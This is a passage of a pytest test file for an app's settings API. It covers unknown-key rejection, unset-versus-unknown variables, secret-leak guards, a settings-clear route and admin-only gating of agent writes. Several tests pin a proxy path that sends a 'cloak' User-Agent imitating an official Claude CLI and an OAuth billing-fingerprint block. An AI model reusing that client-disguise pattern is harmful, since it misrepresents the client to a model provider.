    assert body["x-ai/grok-4"]["supported_reasoning_efforts"] == [
        "off", "low", "medium", "high", "xhigh",
    ]
    assert body["x-ai/grok-4"]["max_reasoning_effort"] == "xhigh"
    # Bare ids (native catalogs, e.g. Anthropic) keep the family ladder.
    assert body["claude-opus-4-8"]["supported_reasoning_efforts"] == [
        "off", "low", "medium", "high", "xhigh", "max",
    ]
    assert body["claude-opus-4-8"]["max_reasoning_effort"] == "max"


# ── Config-surface honesty (2026-08-10 outage pass) ─────────────────────────
# Three ways the surface lied about itself: unknown PATCH keys silently
# dropped with a success response, /env show advertising keys the update
# model could not write, and known-but-unset settings 404ing as "Unknown".


def test_patch_settings_unknown_key_is_rejected_not_ignored(
    tmp_path: Path, monkeypatch
):
    """An unknown field 400s with a near-match hint and applies NOTHING.

    Pydantic's extra="ignore" default silently dropped unknown keys, so the
    applier saw an empty update and every caller reported success for a write
    that never happened (the NYMERIA_PUBLIC_URL 74-day outage). All-or-nothing:
    the known sibling in the same request must not land either.
    """
    monkeypatch.setenv("LLM_MODEL", "old-model")
    env_path = tmp_path / ".env"
    env_path.write_text("LLM_MODEL=old-model\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_model": "new-model", "nymeria_public_urll": "https://x.example"},
    )

    assert response.status_code == 400
    detail = response.json()["detail"]
    assert "nymeria_public_urll" in detail
    assert "Did you mean" in detail
    assert "nymeria_public_url (NYMERIA_PUBLIC_URL)" in detail
    env_text = env_path.read_text(encoding="utf-8")
    assert "LLM_MODEL=old-model" in env_text
    assert "new-model" not in env_text


def test_patch_settings_from_an_older_client_drops_retired_tier_keys(
    tmp_path: Path, monkeypatch
):
    """B5: released desktop/mobile builds send llm_fast_model and
    llm_smart_model on every LLM-tab save. Those keys are retired, so they
    are dropped (never written) while the rest of that save applies, instead
    of the whole save being refused as unknown."""
    monkeypatch.setenv("LLM_MODEL", "old-model")
    env_path = tmp_path / ".env"
    env_path.write_text("LLM_MODEL=old-model\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={
            "llm_model": "new-model",
            "llm_fast_model": "claude-haiku-4-5",
            "llm_smart_model": "",
        },
    )

    assert response.status_code == 200, response.text
    assert response.json()["updated"] == ["llm_model"]
    env_text = env_path.read_text(encoding="utf-8")
    assert "LLM_MODEL=new-model" in env_text
    assert "LLM_FAST_MODEL" not in env_text
    assert "LLM_SMART_MODEL" not in env_text

    # The drop is narrow: a genuinely unknown key still refuses the save.
    refused = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_model": "other", "llm_fast_modell": "x"},
    )
    assert refused.status_code == 400


def test_patch_settings_refuses_a_role_name_as_the_background_model(
    tmp_path: Path, monkeypatch
):
    env_path = tmp_path / ".env"
    env_path.write_text("LLM_MODEL=old-model\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    for role in ("main", "fast"):
        response = client.patch(
            "/settings", headers=_auth(token), json={"llm_background_model": role}
        )
        assert response.status_code == 422, response.text
        assert "role name, not a model id" in response.text
    assert "LLM_BACKGROUND_MODEL" not in env_path.read_text(encoding="utf-8")


def test_get_settings_background_resolved_is_null_when_unset(
    tmp_path: Path, monkeypatch
):
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)
    body = client.get("/settings", headers=_auth(token)).json()
    assert body["llm_background_model"] is None
    assert body["llm_background_model_resolved"] is None
    assert "llm_fast_model" not in body and "llm_smart_model_resolved" not in body


def test_patch_settings_env_show_advertised_key_is_settable(
    tmp_path: Path, monkeypatch
):
    """redis_url is advertised in /env show and listed restart-required, so a
    PATCH must actually persist it. It was one of 30 advertised keys missing
    from the update model, whose writes false-succeeded."""
    monkeypatch.setenv("REDIS_URL", "redis://old:6379/0")
    env_path = tmp_path / ".env"
    env_path.write_text("REDIS_URL=redis://old:6379/0\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"redis_url": "redis://elsewhere:6379/0"},
    )

    assert response.status_code == 200
    body = response.json()
    assert body["updated"] == ["redis_url"]
    assert body["restart_required"] is True
    assert "REDIS_URL=redis://elsewhere:6379/0" in env_path.read_text(encoding="utf-8")


def test_get_env_var_known_but_unset_is_not_unknown(tmp_path: Path, monkeypatch):
    """A real settings field that is unset returns value null, not 404.

    Unset and unknown are different answers; conflating them made /env get
    report "Unknown variable" for NYMERIA_PUBLIC_URL, hiding the one variable
    the outage turned on.
    """
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/settings/env/NYMERIA_PUBLIC_URL", headers=_auth(token)
    )

    assert response.status_code == 200
    body = response.json()
    assert body["name"] == "nymeria_public_url"
    assert body["value"] is None

    unknown = client.get(
        "/settings/env/definitely_not_a_setting", headers=_auth(token)
    )
    assert unknown.status_code == 404


def test_get_env_var_hidden_setting_stays_unknown(tmp_path: Path, monkeypatch):
    """The unset-vs-unknown fix must not resurrect hidden settings."""
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get("/settings/env/nymeria_api_key", headers=_auth(token))

    assert response.status_code == 404


def test_env_listing_includes_nymeria_public_url(tmp_path: Path, monkeypatch):
    """/env show lists the field OAuth auth_code flows depend on."""
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get("/settings/env", headers=_auth(token))

    assert response.status_code == 200
    names = {e["name"] for e in response.json()["entries"]}
    assert "nymeria_public_url" in names


def test_patch_settings_public_url_warns_on_safelinks_wrapper(
    tmp_path: Path, monkeypatch
):
    """A Safe Links wrapper value persists but warns with the unwrapped URL.

    The outage fix itself nearly stored an Outlook Safe Links redirector as
    the public base URL; the write succeeds (warn, not block) but the response
    names the wrapper and the wrapped destination.
    """
    monkeypatch.setenv("NYMERIA_PUBLIC_URL", "")
    env_path = tmp_path / ".env"
    env_path.write_text("", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    wrapped = (
        "https://aus01.safelinks.protection.outlook.com/?url="
        "https%3A%2F%2Fnymeria.example.com%2F&data=05%7C02"
    )
    response = client.patch(
        "/settings", headers=_auth(token), json={"nymeria_public_url": wrapped}
    )

    assert response.status_code == 200
    body = response.json()
    assert body["updated"] == ["nymeria_public_url"]
    assert body["warnings"], "expected a Safe Links warning"
    assert "Safe Links" in body["warnings"][0]
    assert "https://nymeria.example.com/" in body["warnings"][0]
    assert "NYMERIA_PUBLIC_URL=" in env_path.read_text(encoding="utf-8")

    clean = client.patch(
        "/settings",
        headers=_auth(token),
        json={"nymeria_public_url": "https://nymeria.example.com"},
    )
    assert clean.status_code == 200
    assert clean.json()["warnings"] == []


def test_command_backend_update_settings_rejects_unknown_key(
    tmp_path: Path, monkeypatch
):
    """The in-process slash-command path surfaces the same 400, converted to
    the httpx error shape the dispatcher renders (two-shape invariant)."""
    monkeypatch.setenv("LLM_MODEL", "old")
    env_path = tmp_path / ".env"
    env_path.write_text("LLM_MODEL=old\n", encoding="utf-8")
    backend, _agent = _backend_client(tmp_path)

    with pytest.raises(httpx.HTTPStatusError) as excinfo:
        asyncio.run(
            backend.update_settings(
                llm_model="new-model", nymeria_public_urll="https://x.example"
            )
        )

    assert excinfo.value.response.status_code == 400
    assert "nymeria_public_urll" in str(excinfo.value)
    # All-or-nothing on the in-process path too: the known sibling in the
    # same call must not land.
    env_text = env_path.read_text(encoding="utf-8")
    assert "LLM_MODEL=old" in env_text
    assert "new-model" not in env_text


def test_command_backend_get_env_var_known_but_unset(tmp_path: Path):
    """The in-process env reveal distinguishes unset from unknown too."""
    backend, _agent = _backend_client(tmp_path)

    result = asyncio.run(backend.get_env_var("NYMERIA_PUBLIC_URL"))

    assert result["name"] == "nymeria_public_url"
    assert result["value"] is None

    with pytest.raises(httpx.HTTPStatusError) as excinfo:
        asyncio.run(backend.get_env_var("definitely_not_a_setting"))
    assert excinfo.value.response.status_code == 404


# ── Review fix round (same pass): value validation, warning robustness ──────


def test_patch_settings_out_of_range_value_rejected_before_write(
    tmp_path: Path, monkeypatch
):
    """Values violating the REAL Settings constraints 400 before the env write.

    The env write precedes the hot-reload; without the applier's
    Settings-field validation an out-of-range value persists and every
    subsequent get_settings() raises, bricking the API across restarts.
    llm_temperature (ge=0, le=2 on Settings, unconstrained on the update
    model) exercises the applier gate; twitch_buffer_size (constraint
    mirrored onto the update model) exercises the request-layer 422.
    """
    monkeypatch.setenv("LLM_TEMPERATURE", "1.0")
    env_path = tmp_path / ".env"
    env_path.write_text("LLM_TEMPERATURE=1.0\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings", headers=_auth(token), json={"llm_temperature": 99}
    )

    assert response.status_code == 400
    assert "llm_temperature" in response.json()["detail"]
    assert "LLM_TEMPERATURE=1.0" in env_path.read_text(encoding="utf-8")

    mirrored = client.patch(
        "/settings", headers=_auth(token), json={"twitch_buffer_size": 10}
    )
    assert mirrored.status_code == 422
    assert "TWITCH_BUFFER_SIZE" not in env_path.read_text(encoding="utf-8")

    # The surface still works afterwards: nothing was persisted or bricked.
    follow_up = client.get("/settings/env", headers=_auth(token))
    assert follow_up.status_code == 200


def test_public_url_warning_survives_malformed_value(tmp_path: Path, monkeypatch):
    """The advisory helper never crashes on pasted junk (urlsplit ValueError)."""
    monkeypatch.setenv("NYMERIA_PUBLIC_URL", "")
    env_path = tmp_path / ".env"
    env_path.write_text("", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings", headers=_auth(token), json={"nymeria_public_url": "https://[::1"}
    )

    assert response.status_code == 200
    assert response.json()["warnings"], "expected an unparseable-URL warning"
    assert "does not look like" in response.json()["warnings"][0]


def test_public_url_warning_branches():
    """Direct unit sweep of the wrapper heuristics, dot-boundary included."""
    from nymeria.api.routers.settings import _public_url_warnings

    assert _public_url_warnings("nymeria.example.com")  # no scheme
    assert _public_url_warnings("ftp://nymeria.example.com")  # wrong scheme
    urldefense = _public_url_warnings(
        "https://urldefense.com/v3/__https://nymeria.example.com__;!!x"
    )
    assert urldefense and "urldefense" in urldefense[0]
    assert _public_url_warnings("https://sub.urldefense.proofpoint.com/v2/x")
    # Dot boundary: lookalike hosts must not trip the vendor patterns.
    assert _public_url_warnings("https://mysafelinks.protection.outlook.com/") == []
    # Userinfo trick: the wrapper host in the userinfo position is not the host.
    assert (
        _public_url_warnings("https://safelinks.protection.outlook.com@example.com/")
        == []
    )
    assert _public_url_warnings("https://nymeria.example.com/") == []


def test_get_env_var_rejects_model_methods(tmp_path: Path, monkeypatch):
    """Attribute probing is out: /env get model_dump must not dump Settings.

    hasattr answers True for BaseModel methods, and the bound-method repr
    embeds the full Settings state, every secret unmasked, labeled
    is_secret false. Only real model fields resolve.
    """
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    for probe in ("model_dump", "dict", "json", "copy", "model_copy"):
        response = client.get(f"/settings/env/{probe}", headers=_auth(token))
        assert response.status_code == 404, probe


def test_get_env_var_accepts_divergent_env_var_spelling(
    tmp_path: Path, monkeypatch
):
    """/env get speaks env-var names too: AWS_ACCESS_KEY_ID resolves to the
    s3_access_key_id field instead of answering Unknown (read/write symmetry
    with /env set)."""
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get("/settings/env/AWS_ACCESS_KEY_ID", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["name"] == "s3_access_key_id"
    assert body["env_var"] == "AWS_ACCESS_KEY_ID"


def test_command_backend_update_settings_rejects_bad_typed_value(
    tmp_path: Path, monkeypatch
):
    """A wrong-typed value on the in-process path is a 400, not a stack trace."""
    backend, _agent = _backend_client(tmp_path)

    with pytest.raises(httpx.HTTPStatusError) as excinfo:
        asyncio.run(backend.update_settings(twitch_pulse_enabled="maybe"))

    assert excinfo.value.response.status_code == 400
    assert "twitch_pulse_enabled" in str(excinfo.value)


def test_command_backend_clearing_public_url(tmp_path: Path, monkeypatch):
    """nymeria_public_url is clearable: an explicit None writes an empty var.

    Pins the _CLEARABLE_NULL_SETTINGS entry; without it a wrong public URL
    could never be unset through the API.
    """
    monkeypatch.setenv("NYMERIA_PUBLIC_URL", "https://old.example.com")
    env_path = tmp_path / ".env"
    env_path.write_text("NYMERIA_PUBLIC_URL=https://old.example.com\n", encoding="utf-8")
    backend, _agent = _backend_client(tmp_path)

    result = asyncio.run(backend.update_settings(nymeria_public_url=None))

    assert result["updated"] == ["nymeria_public_url"]
    env_text = env_path.read_text(encoding="utf-8")
    assert "NYMERIA_PUBLIC_URL=https://old.example.com" not in env_text


def test_llm_provider_test_sends_billing_block_and_beta_on_cliproxy(
    tmp_path: Path,
    monkeypatch,
):
    """The anthropic probe mirrors the production CLIProxy path: safe
    Anthropic-Beta override plus the OAuth billing fingerprint. Without the
    block, premium Claude models 429 through CLIProxy on a valid token (the
    documented standalone-script gotcha), so /provider test reported a
    healthy route as failed (live 2026-08-10)."""
    from nymeria.vendor.react_agent.cliproxy import (
        CLIPROXY_ANTHROPIC_BETA_HEADER,
        CLIPROXY_BILLING_SYSTEM_BLOCK,
    )

    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "anthropic",
            "llm_model": "claude-opus-5",
            "api_key": "cpx-secret-key",
            "llm_base_url": "http://localhost:8318",
        },
    )

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["headers"]["Anthropic-Beta"] == CLIPROXY_ANTHROPIC_BETA_HEADER
    assert call["json"]["system"] == [dict(CLIPROXY_BILLING_SYSTEM_BLOCK)]


def test_llm_provider_test_direct_anthropic_keeps_sdk_default_headers(
    tmp_path: Path,
    monkeypatch,
):
    """Direct api.anthropic.com probes stay on default headers: no beta
    override, no billing block (the CLIProxy treatment is proxy-scoped)."""
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "anthropic",
            "llm_model": "claude-opus-5",
            "api_key": "sk-ant-real",
        },
    )

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert "Anthropic-Beta" not in call["headers"]
    assert "system" not in call["json"]
    assert "User-Agent" not in call["headers"]


def test_llm_provider_test_custom_non_cliproxy_base_gets_no_cliproxy_treatment(
    tmp_path: Path,
    monkeypatch,
):
    """The CLIProxy scoping guard: a custom base that is NOT CLIProxy-shaped
    keeps the cloak UA (any-custom-base contract) but must NOT gain the
    Anthropic-Beta override or the billing block (review finding: the
    guard was previously untested; deleting it passed the suite)."""
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "anthropic",
            "llm_model": "claude-opus-5",
            "api_key": "sk-ant-real",
            "llm_base_url": "https://gateway.example.com",
        },
    )

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["headers"]["User-Agent"] == "claude-cli/2.1.113"
    assert "Anthropic-Beta" not in call["headers"]
    assert "system" not in call["json"]


def test_patch_settings_persists_to_the_shape_named_runtime_file(
    tmp_path: Path,
    monkeypatch,
):
    # #254: on the container shapes the project root is the image tree, and a
    # write there (the old /app/.env) died on every recreate. With
    # NYMERIA_SETTINGS_FILE set the write lands in that file instead, and the
    # root dotenv is left alone.
    from nymeria.config import settings as settings_mod

    monkeypatch.delenv("LLM_MODEL", raising=False)
    monkeypatch.setattr(settings_mod, "PROJECT_ROOT", tmp_path)
    monkeypatch.setattr(settings_mod, "_PROCESS_ROOT", tmp_path)
    root_env = tmp_path / ".env"
    root_env.write_text("LLM_MODEL=from-image-tree\n", encoding="utf-8")
    runtime = tmp_path / "volume" / "settings.env"
    runtime.parent.mkdir()
    monkeypatch.setenv("NYMERIA_SETTINGS_FILE", str(runtime))
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings", headers=_auth(token), json={"llm_model": "saved-in-app"}
    )

    assert response.status_code == 200
    assert "LLM_MODEL=saved-in-app" in runtime.read_text(encoding="utf-8")
    assert runtime.stat().st_mode & 0o777 == 0o600
    assert root_env.read_text(encoding="utf-8") == "LLM_MODEL=from-image-tree\n"


def test_patch_settings_refuses_a_container_pinned_key_while_the_file_is_set(
    tmp_path: Path,
    monkeypatch,
):
    # #254 review: nymeria_data_dir is PATCHable, and saved to the durable
    # runtime file it would outlive every recreate. Refused with the place it
    # is really set, and nothing is written.
    from nymeria.config import settings as settings_mod

    monkeypatch.setattr(settings_mod, "PROJECT_ROOT", tmp_path)
    monkeypatch.setattr(settings_mod, "_PROCESS_ROOT", tmp_path)
    runtime = tmp_path / "volume" / "settings.env"
    runtime.parent.mkdir()
    monkeypatch.setenv("NYMERIA_SETTINGS_FILE", str(runtime))
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"nymeria_data_dir": "/workspace/elsewhere", "llm_model": "m"},
    )

    assert response.status_code == 400
    detail = response.json()["detail"]
    assert "NYMERIA_DATA_DIR" in detail and "compose" in detail
    assert not runtime.exists()


# -- #434: DELETE /settings/env/{key}, the clear path -----------------------
#
# On the container shapes a value saved in the app lives in the runtime
# settings file, which loads last and beats the `.env.docker` value. These
# boot a container-shaped process (project root /app, file on the /data
# volume, the boot load run for real) and clear through the route. Every
# value is a dummy whose marker must never appear in a response.

DUMMY_434 = "dummy-434"


@pytest.fixture
def container_shape(tmp_path: Path, monkeypatch):
    """A booted container shape: returns (app root, runtime file, boot fn).

    ``boot(file_text, **env)`` sets the compose environment (None = unset),
    writes the runtime file, and runs the real boot load, which captures the
    baseline. Load suppression is lifted the same sanctioned way
    test_settings_runtime_file.py does: both roots are tmp.
    """
    from nymeria.config import settings as settings_mod

    settings_mod.reset_env_loading_state_for_tests()
    app = tmp_path / "app"
    data = tmp_path / "data"
    app.mkdir()
    data.mkdir()
    monkeypatch.setattr(settings_mod, "PROJECT_ROOT", app)
    monkeypatch.setattr(settings_mod, "_PROCESS_ROOT", app)
    monkeypatch.setattr(settings_mod, "_env_file_loading_suppressed", False)
    runtime = data / "settings.env"
    monkeypatch.setenv("NYMERIA_SETTINGS_FILE", str(runtime))

    def boot(file_text: str, **env: str | None) -> None:
        for key, value in env.items():
            if value is None:
                monkeypatch.delenv(key, raising=False)
            else:
                monkeypatch.setenv(key, value)
        runtime.write_text(file_text, encoding="utf-8")
        settings_mod.reset_env_loading_state_for_tests()
        settings_mod.load_env_files_into_environ(force=True)

    yield app, runtime, boot
    settings_mod.reset_env_loading_state_for_tests()


def _container_client(monkeypatch, tmp_path: Path, app: Path):
    client, agent, token, provider = _client(
        monkeypatch, tmp_path, settings=FakeSettings(project_root=app, data_dir=tmp_path)
    )
    _settle(provider)
    return client, agent, token, provider


def test_clear_removes_every_saved_line_and_restores_the_value_set_elsewhere(
    container_shape, tmp_path: Path, monkeypatch
):
    from nymeria.config import settings as settings_mod

    app, runtime, boot = container_shape
    boot(
        "# saved in the app\n"
        f"OPENAI_API_KEY=sk-{DUMMY_434}-old\n"
        "TWITCH_CHANNEL=saved-in-app\n"
        f"OPENAI_API_KEY=sk-{DUMMY_434}-dup\n",
        OPENAI_API_KEY=f"cpx-{DUMMY_434}-gatekeeper",
        TWITCH_CHANNEL=None,
    )
    client, agent, token, provider = _container_client(monkeypatch, tmp_path, app)
    assert provider.settings.openai_api_key == f"sk-{DUMMY_434}-dup"
    assert settings_mod.runtime_settings_overrides() == ("OPENAI_API_KEY",)

    response = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["cleared"] == "OPENAI_API_KEY"
    assert body["source"] == "elsewhere"
    assert body["credential"] is True
    assert body["direct_slot"] == "OPENAI_DIRECT_API_KEY"
    assert body["restart_required"] is False
    assert "value set elsewhere" in body["message"]
    # Data-loss honesty: the app's copy is gone, and where a real key goes.
    assert "/settings set OPENAI_DIRECT_API_KEY" in body["message"]
    assert DUMMY_434 not in response.text
    text = runtime.read_text(encoding="utf-8")
    assert "OPENAI_API_KEY" not in text
    assert text.splitlines() == ["# saved in the app", "TWITCH_CHANNEL=saved-in-app"]
    assert runtime.stat().st_mode & 0o777 == 0o600
    # The process is back on the compose value, and the agent re-bound to it
    # with the LLM graph rebuilt (the key is baked into the model client).
    assert os.environ["OPENAI_API_KEY"] == f"cpx-{DUMMY_434}-gatekeeper"
    assert agent.settings.openai_api_key == f"cpx-{DUMMY_434}-gatekeeper"
    assert agent.graph_rebuilds == ["sync", "async"]
    assert settings_mod.runtime_settings_overrides() == ()


def test_the_next_read_serves_the_restored_value(
    container_shape, tmp_path: Path, monkeypatch
):
    # Lowercase field spelling resolves to the env-var line.
    app, _runtime, boot = container_shape
    boot("LLM_MODEL=saved-in-app\n", LLM_MODEL="from-env-docker")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    assert client.get("/settings", headers=_auth(token)).json()["llm_model"] == "saved-in-app"

    response = client.delete("/settings/env/llm_model", headers=_auth(token))

    assert response.status_code == 200
    assert response.json()["credential"] is False
    assert client.get("/settings", headers=_auth(token)).json()["llm_model"] == "from-env-docker"


def test_clear_unsets_a_key_nothing_else_sets(container_shape, tmp_path: Path, monkeypatch):
    app, runtime, boot = container_shape
    boot("TWITCH_CHANNEL=saved-in-app\nLLM_MODEL=kept\n", TWITCH_CHANNEL=None)
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    body = client.delete("/settings/env/twitch_channel", headers=_auth(token)).json()

    # The whole reply contract: the command layer reads `source` and
    # `credential` without fallbacks, and its fake mirrors this key set.
    assert set(body) == {
        "message", "cleared", "field", "updated", "source", "credential",
        "direct_slot", "restart_required",
    }
    assert body["source"] == "unset"
    assert "now unset" in body["message"]
    assert "TWITCH_CHANNEL" not in os.environ
    assert runtime.read_text(encoding="utf-8") == "LLM_MODEL=kept\n"


def test_clear_after_a_reload_still_restores_the_boot_value(
    container_shape, tmp_path: Path, monkeypatch
):
    # The reload re-applies the file over os.environ; a baseline re-captured
    # then would "restore" the very value being cleared.
    app, _runtime, boot = container_shape
    boot(f"OPENAI_API_KEY=sk-{DUMMY_434}\n", OPENAI_API_KEY=f"cpx-{DUMMY_434}")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    assert client.post("/settings/reload", headers=_auth(token)).status_code == 200

    response = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 200
    assert os.environ["OPENAI_API_KEY"] == f"cpx-{DUMMY_434}"


def test_an_in_app_save_after_boot_is_reported_and_clearable(
    container_shape, tmp_path: Path, monkeypatch
):
    from nymeria.config import settings as settings_mod

    app, runtime, boot = container_shape
    boot("", LLM_MODEL="from-env-docker")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    client.patch("/settings", headers=_auth(token), json={"llm_model": "saved-in-app"})

    assert settings_mod.runtime_settings_overrides() == ("LLM_MODEL",)
    client.delete("/settings/env/LLM_MODEL", headers=_auth(token))
    assert os.environ["LLM_MODEL"] == "from-env-docker"
    assert "LLM_MODEL" not in runtime.read_text(encoding="utf-8")


def test_clearing_a_key_that_is_not_saved_changes_nothing(
    container_shape, tmp_path: Path, monkeypatch
):
    app, runtime, boot = container_shape
    boot("# app settings\nLLM_MODEL=saved-in-app\n", OPENAI_API_KEY=f"cpx-{DUMMY_434}")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    before = runtime.read_bytes()

    response = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 404
    assert "not saved in the app" in response.json()["detail"]
    assert "nothing to clear" in response.json()["detail"]
    assert runtime.read_bytes() == before
    assert os.environ["OPENAI_API_KEY"] == f"cpx-{DUMMY_434}"


def test_clear_refuses_honestly_where_no_runtime_file_exists(tmp_path: Path, monkeypatch):
    # Slim and native installs: the app's own config file IS the settings.
    from nymeria.config import settings as settings_mod

    monkeypatch.setattr(settings_mod, "PROJECT_ROOT", tmp_path)
    monkeypatch.setattr(settings_mod, "_PROCESS_ROOT", tmp_path)
    monkeypatch.delenv("NYMERIA_SETTINGS_FILE", raising=False)
    config = tmp_path / "config.env"
    config.write_text(f"OPENAI_API_KEY=sk-{DUMMY_434}\n", encoding="utf-8")
    monkeypatch.setenv("OPENAI_API_KEY", f"sk-{DUMMY_434}")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)
    before = config.read_bytes()

    response = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 400
    detail = response.json()["detail"]
    assert str(config) in detail and "/settings set" in detail
    assert config.read_bytes() == before
    assert os.environ["OPENAI_API_KEY"] == f"sk-{DUMMY_434}"


def test_clear_never_touches_this_processes_file_for_another_root(
    container_shape, tmp_path: Path, monkeypatch
):
    # The runtime file belongs to THIS process's root only (#254); a settings
    # object for another install never reaches it, by write or by clear.
    _app, runtime, boot = container_shape
    boot(f"OPENAI_API_KEY=sk-{DUMMY_434}\n", OPENAI_API_KEY=f"cpx-{DUMMY_434}")
    other = tmp_path / "other-install"
    other.mkdir()
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, other)
    before = runtime.read_bytes()

    response = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 400
    assert runtime.read_bytes() == before
    assert os.environ["OPENAI_API_KEY"] == f"sk-{DUMMY_434}"


def test_clear_is_admin_only_and_gates_agent_writes(
    container_shape, tmp_path: Path, monkeypatch
):
    app, runtime, boot = container_shape
    boot("HOOKS_ENABLED=false\n", HOOKS_ENABLED="true")
    client, agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    agent.accounts_repo.create_user("alice", "alice@example.com", "Alice")
    user_token = agent.accounts_repo.issue_token("alice")
    before = runtime.read_bytes()

    as_user = client.delete("/settings/env/HOOKS_ENABLED", headers=_auth(user_token))
    as_agent = client.delete(
        "/settings/env/HOOKS_ENABLED?gate_agent_writes=true", headers=_auth(token)
    )

    assert as_user.status_code == 403
    assert as_agent.status_code == 403
    assert "hooks_enabled" in as_agent.json()["detail"]
    assert runtime.read_bytes() == before
    assert os.environ["HOOKS_ENABLED"] == "false"
    # The same clear by a human admin applies.
    assert client.delete("/settings/env/HOOKS_ENABLED", headers=_auth(token)).status_code == 200
    assert os.environ["HOOKS_ENABLED"] == "true"


@pytest.mark.parametrize("bad_key", [f"sk-{DUMMY_434}-pasted", "1BAD", "has space"])
def test_a_malformed_key_is_rejected_before_any_write(
    container_shape, tmp_path: Path, monkeypatch, bad_key: str
):
    app, runtime, boot = container_shape
    boot(f"OPENAI_API_KEY=sk-{DUMMY_434}\n", OPENAI_API_KEY="cpx-x")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    before = runtime.read_bytes()

    response = client.delete(f"/settings/env/{bad_key}", headers=_auth(token))

    assert response.status_code == 400
    assert "not a setting name" in response.json()["detail"]
    assert bad_key not in response.text  # it may be a pasted value
    assert runtime.read_bytes() == before


def test_clearing_a_container_pinned_line_leaves_the_pinned_value(
    container_shape, tmp_path: Path, monkeypatch
):
    app, runtime, boot = container_shape
    boot(
        "NYMERIA_DATA_DIR=/workspace/elsewhere\nLLM_MODEL=kept\n",
        NYMERIA_DATA_DIR="/data",
    )
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    body = client.delete("/settings/env/NYMERIA_DATA_DIR", headers=_auth(token)).json()

    assert body["source"] == "pinned"
    assert "container configuration fixes its value" in body["message"]
    # NYMERIA_DATA_DIR is a restart-required key, but a pinned line never
    # moved the value, so there is nothing for a restart to apply.
    assert body["restart_required"] is False
    assert "/restart api" not in body["message"]
    assert runtime.read_text(encoding="utf-8") == "LLM_MODEL=kept\n"
    assert os.environ["NYMERIA_DATA_DIR"] == "/data"


def test_clear_rolls_back_when_the_value_set_elsewhere_is_invalid(
    container_shape, tmp_path: Path, monkeypatch
):
    # The app's copy was masking an out-of-range compose value: restoring it
    # would leave a process that cannot build its settings (500 everywhere).
    app, runtime, boot = container_shape
    boot("TWITCH_BUFFER_SIZE=500\n", TWITCH_BUFFER_SIZE="10")
    client, agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    before = runtime.read_bytes()

    response = client.delete("/settings/env/TWITCH_BUFFER_SIZE", headers=_auth(token))

    assert response.status_code == 400
    assert "twitch_buffer_size" in response.json()["detail"].lower()
    assert runtime.read_bytes() == before
    assert os.environ["TWITCH_BUFFER_SIZE"] == "500"
    assert agent.graph_rebuilds == []
    assert client.get("/settings/env", headers=_auth(token)).status_code == 200


def test_a_read_failure_after_the_check_is_the_same_400_and_changes_nothing(
    container_shape, tmp_path: Path, monkeypatch
):
    # #435 review S4: the file half moved into the config layer; a read that
    # fails there (the file changed since the route's own check) still
    # answers 400 with the process value rolled back, never a 500.
    app, runtime, boot = container_shape
    boot(f"OPENAI_API_KEY=sk-{DUMMY_434}\n", OPENAI_API_KEY=f"cpx-{DUMMY_434}")
